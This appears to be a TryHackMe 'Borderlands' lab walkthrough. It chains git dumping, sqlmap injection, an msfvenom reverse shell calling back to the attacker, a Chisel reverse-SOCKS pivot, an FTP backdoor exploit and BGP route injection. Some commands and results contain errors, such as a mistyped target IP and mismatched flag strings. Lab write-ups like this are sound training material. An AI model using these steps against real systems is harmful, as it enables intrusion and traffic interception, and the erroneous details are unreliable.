# 🏴‍☠️ Borderlands — TryHackMe

<p align="center">
  <img src="https://img.shields.io/badge/TryHackMe-Borderlands-red?style=for-the-badge&logo=tryhackme&logoColor=white" alt="TryHackMe Borderlands">
  <img src="https://img.shields.io/badge/Walkthrough-Sequential-blue?style=for-the-badge" alt="Sequential Walkthrough">
  <img src="https://img.shields.io/badge/Focus-Red%20Team-black?style=for-the-badge" alt="Red Team">
</p>

<p align="center">
  <b>APK → Exposed Git → SQL Injection → Shell → Pivot → FTP → BGP Hijack</b>
</p>

---

## 📚 Table of Contents

- [📱 Task 1-1 — APK Flag](#-task-1-1--apk-flag)
- [🌐 Task 1-2 — Web Flag](#-task-1-2--web-flag)
- [🗂️ Task 1-3 — Git Flag](#️-task-1-3--git-flag)
- [💉 Task 1-4 — SQL Injection → Shell → Flags](#-task-1-4--sql-injection--shell--flags)
- [🕳️ Task 1-5 — Pivoting with Chisel + Proxychains](#️-task-1-5--pivoting-with-chisel--proxychains)
- [📡 Task 1-6 — Exploit FTP on the Router](#-task-1-6--exploit-ftp-on-the-router)
- [🌐 Task 1-7 — BGP Hijacking](#-task-1-7--bgp-hijacking)
- [🧭 One-line Recap](#-one-line-recap)
- [💡 Tips](#-tips)

---

## 📱 Task 1-1 — APK Flag

```bash
# Download the APK from the web app (link on the main page).
jadx mobile-app-prototype.apk          # Decompile APK to read Java source.
apktool d mobile-app-prototype.apk | grep -rn 'encrypted_api_key'  # Find the encrypted key string.
```

> **🔎 Observation:** We compared the encrypted key with plaintext from a later task.

```text
Encrypted: CBQOSTEFZNL5U8LJB2hhBTDvQi2zQo
Plaintext: ANDVOWLDLAS5Q8OQZ2tu
```

The consistent character spacing indicated a **Vigenère cipher**.

> **🧩 Result:** Frequency analysis + known-plaintext cracked it — plaintext started with `AND`.

---

## 🌐 Task 1-2 — Web Flag

```bash
sudo nmap -A <machine-ip>              # Scan the target to find open ports and services.
```

The web app runs on **port 80**. Accessing `/.git` returned a **403**, hinting at an exposed Git repository.

```bash
git clone https://github.com/lijiejie/GitHack   # Clone the GitHack tool.
python GitHack.py http://<machine-ip>/.git/     # Dump the entire Git repository.
```

> **🚩 Result:** Inside the dumped files → **web flag** in `home.php`.

---

## 🗂️ Task 1-3 — Git Flag

### 🔍 How We Enumerated the Git Logs

Git exposes more than just the working files — it also exposes **logs and refs** that reveal the commit history, including commits that were later "reverted" or "removed".

We accessed these sequentially:

```text
http://<machine-ip>/.git/HEAD                     # Shows which branch HEAD points to.
http://<machine-ip>/.git/logs/HEAD                # Shows every commit that HEAD has pointed to (the full history!).
http://<machine-ip>/.git/refs/heads/main          # Shows the current commit hash for the main branch.
http://<machine-ip>/.git/logs/refs/heads/main     # Shows the log of the main branch.
```

> **⭐ Goldmine:** The `.git/logs/HEAD` file lists every commit hash in order, including the one where the author "removed sensitive data":

```text
79c9539b6566b06d6dec2755fdf58f5f9ec8822f
```

### 📦 Why Put the Object Under `/objects/79/`?

Git stores objects in `.git/objects/` using a simple rule:

> **The first 2 characters of the SHA-1 hash become the folder name. The remaining 38 characters become the file name.**

For the hash `79c9539b6566b06d6dec2755fdf58f5f9ec8822f`:

| Part | Value |
|:---|:---|
| **First 2 chars (folder)** | `79` |
| **Remaining 38 chars (file)** | `c9539b6566b06d6dec2755fdf58f5f9ec8822f` |

So the file lives at:

```text
.git/objects/79/c9539b6566b06d6dec2755fdf58f5f9ec8822f
```

> ⚠️ **Note:** You must create the folder `79` and place the downloaded file inside it — Git won't recognise the object otherwise.

### 📦 Why Put the Next Object Under `/objects/51/`?

When we read the commit object, it pointed to a **tree object** with hash:

```text
51d63292792fb7f97728cd3dcaac3ef364f374ba
```

Applying the same rule:

| Rule | Value |
|:---|:---|
| First 2 chars | `51` |
| Remaining chars | `d63292792fb7f97728cd3dcaac3ef364f374ba` |

So this object goes under:

```text
.git/objects/51/d63292792fb7f97728cd3dcaac3ef364f374ba
```

> ⚠️ **Remember:** It's `/objects/51/`, not `/objects/59/`. The first two characters of the hash **always** determine the folder — no exceptions.

### 🧪 The Full Command Sequence

```bash
# Visit http://<machine-ip>/.git/logs/HEAD to enumerate commit history.
# Commit that removed sensitive data: 79c9539b6566b06d6dec2755fdf58f5f9ec8822f

git init                               # Create a dummy local Git repo.
# Download the object file from:
#   http://<machine-ip>/.git/objects/79/c9539b6566b06d6dec2755fdf58f5f9ec8822f
# Place it inside .git/objects/79/ in your dummy repo.

git cat-file -p 79c9539b6566b06d6dec2755fdf58f5f9ec8822f   # Read the commit object.
# → tree object: 51d63292792fb7f97728cd3dcaac3ef364f374ba

# Download that tree object from:
#   http://<machine-ip>/.git/objects/51/d63292792fb7f97728cd3dcaac3ef364f374ba
# Place it inside .git/objects/51/ in your dummy repo.

git cat-file -p 51d63292792fb7f97728cd3dcaac3ef364f374ba   # Read the tree object.
# → blob api.php: 2229eb414d7945688b90d7cd0a786fd888bcc6a4

# Download the blob from:
#   http://<machine-ip>/.git/objects/22/29eb414d7945688b90d7cd0a786fd888bcc6a4
# Place it inside .git/objects/22/ in your dummy repo.

git cat-file -p 2229eb414d7945688b90d7cd0a786fd888bcc6a4   # Read the blob to get the Git flag.
```

> ✅ **Result:** Git flag and API keys starting with `AND` and `GIT`.

### 🧱 Git Object Pattern

| Hash | Folder | File |
|:---|:---:|:---|
| `79c9539b...` | `79` | `c9539b6566b06d6dec2755fdf58f5f9ec8822f` |
| `51d63292...` | `51` | `d63292792fb7f97728cd3dcaac3ef364f374ba` |
| `2229eb41...` | `22` | `29eb414d7945688b90d7cd0a786fd888bcc6a4` |

> **📌 Rule:** First 2 chars of the hash = folder. Everything else = filename.

---

## 💉 Task 1-4 — SQL Injection → Shell → Flags

### 🎯 Target URL

```text
http://<Machine_IP>/api.php?documentid=1&apikey=WEBLhvOJAH8d50Z4y5G5g4McG1GMGD
```

### 🧪 SQL Injection

```bash
# Save the HTTP request to a file (api.txt), then:
sqlmap -r api.txt --dbs --batch        # Enumerate databases via SQL injection.
# Database found: myfirstwebsite

sqlmap -r api.txt -D myfirstwebsite -T users --dump   # Dump the users table.
john hash.txt                          # Crack the password hash with John the Ripper.
```

Logged into the main website with the cracked credentials.

```bash
sqlmap -r api.txt --os-shell           # Get an OS shell through sqlmap.
```

sqlmap provides a file uploader URL. Build a PHP reverse shell:

```bash
msfvenom -p php/meterpreter/reverse_tcp lhost=<tunnel_IP> lport=4445 -f raw   # Generate PHP reverse shell payload.
# Save the output as sqlshell.php, upload it via sqlmap's uploader.
```

### 🎧 Listener Setup

Set up the listener (before triggering the shell):

```bash
msfconsole                             # Start Metasploit console.
use multi/handler                      # Use the generic handler.
set lhost <tunnel_IP>                  # Set listener IP.
set lport 4445                         # Set listener port.
run                                    # Start listening.
```

Trigger the shell by visiting:

```text
http://<Machine_IP>/sqlshell.php
```

### 🚩 Flags Found

| Flag | Value |
|:---|:---|
| `flag.txt` | starts with `Webapp` |
| `home.php` | API key starting with `WEB` |

---

## 🕳️ Task 1-5 — Pivoting with Chisel + Proxychains

### 🧭 How We Got the Router IP

We guessed it was on the typical **business-local private range** `172.16.X.X` — a common subnet in corporate networks.

The router lived at:

```text
172.16.1.128
```

No scanning was needed inside the internal network; a quick educated guess based on standard private IP ranges saved time.

### 🔗 Chisel + Proxychains

| Tool | Role |
|:---|:---|
| **Chisel** | Builds the tunnel between attacker and victim (control port `8000`). |
| **Chisel SOCKS5** | Opens a local SOCKS5 proxy on the attacker (`1080`). |
| **Proxychains** | Forces your tools to use that SOCKS5 proxy. |

> **💡 Rule:** Chisel builds the pipe; proxychains plugs your tools into it.

```text
[Attacker]                              [Victim]                    [Router]
   |                                       |                           |
   |  Chisel server (port 8000) <-- Chisel client (R:socks)          |
   |                                       |                           |
   |  proxychains.conf:                    |                           |
   |    socks5 127.0.0.1 1080              |                           |
   |         |                             |                           |
   |         v                             |                           |
   |  nmap / python  ---> SOCKS5:1080 ---> forward ---> 172.16.1.128
```

> **🔌 Ports:** `8000` = tunnel control channel · `1080` = local SOCKS5 entry point.

### 📥 Getting Chisel onto the Victim

The SQL uploader refused Chisel, so we used a Python downloader:

```bash
python -m http.server 8001             # Serve files from attacker machine.
# Upload a small Python script that downloads Chisel from our server to the victim.
```

### 🖥️ On the Attacker — Start Chisel Server

```bash
./chisel_x64 server -p 8000 --reverse --socks5   # Start Chisel server on port 8000 with reverse SOCKS5.
```

### 🖥️ On the Victim — Connect Back

```bash
./chisel_x86 client <Your IP>:8000 R:socks &     # Connect to attacker, create reverse SOCKS proxy in background.
```

### ⚙️ On the Attacker — Configure Proxychains

```bash
sudo nano /etc/proxychains.conf        # Edit proxychains config.
# Add at the end:
socks5 127.0.0.1 1080                  # Point proxychains to Chisel's local SOCKS5 port.
```

### 🧰 Using the Tunnel

```bash
proxychains4 nmap -sT -Pn 172.16.1.128          # Scan the internal router through the tunnel.
proxychains4 python exploit.py 172.16.1.128     # Run exploits through the tunnel.
```

---

## 📡 Task 1-6 — Exploit FTP on the Router

- **Exploit-DB:** `49757`
- **Target:** `172.16.1.128`
- **Service:** VFTPD backdoor

```bash
wget https://www.exploit-db.com/exploits/49757   # Download the FTP exploit.
proxychains4 python exploit.py 172.16.128        # Run exploit through proxychains to reach the router.
```

> ✅ **Result:** **root shell** on the router.

---

## 🌐 Task 1-7 — BGP Hijacking

```bash
vtysh                                  # Enter the router configuration shell.
```

### ⚙️ Inside `vtysh`

```bash
config terminal                        # Enter configuration mode.
router bgp 60001                       # Start BGP configuration for AS 60001.
network 172.16.2.0/25                  # Advertise network 172.16.2.0/25.
network 172.16.3.0/25                  # Advertise network 172.16.3.0/25.
end                                    # Exit configuration mode.
clear ip bgp *                         # Reset all BGP sessions to force renegotiation.
```

### 🕵️ Capture Traffic

```bash
tcpdump -i eth0 -A                     # Capture packets on eth0 with ASCII output.
tcpdump -i eth0 -A | grep FLAG:UDP     # Filter for the flag string.
```

### 🚩 Result

```text
FLAG:TCP
```

---

## 🧭 One-line Recap

> **Crack the APK's Vigenère key** → recover secrets from exposed `.git` → **SQLi to shell** → pivot with **Chisel + proxychains** → guess the router at `172.16.x.x` → exploit FTP → **hijack BGP** → read the flag off the wire.

---

## 💡 Tips

> [!TIP]
> **Git object folder rule:** first 2 chars of the SHA-1 hash = folder name, remaining 38 = file name. Always. No exceptions (`/objects/79/`, `/objects/51/`, `/objects/22/`).

> [!TIP]
> **`.git/logs/HEAD`** is the best enumeration point — it lists every commit HEAD has ever pointed to, including "removed" ones.

> [!TIP]
> **Chisel + proxychains:** Chisel builds the tunnel (port `8000`) and opens a local SOCKS5 port (`1080`). Proxychains makes your tools use that port. **Chisel builds it, proxychains uses it.**

> [!TIP]
> **Router IP guess:** business networks almost always use private ranges like `172.16.x.x` — a quick assumption saved time.

> [!TIP]
> **Order matters:** start Chisel server → connect Chisel client → edit `proxychains.conf` → then run tools with `proxychains4`.

> [!TIP]
> **Listener first:** Set up your listener before triggering the reverse shell.

---

<p align="center">
  <b>🏴‍☠️ Happy hacking.</b>
</p>
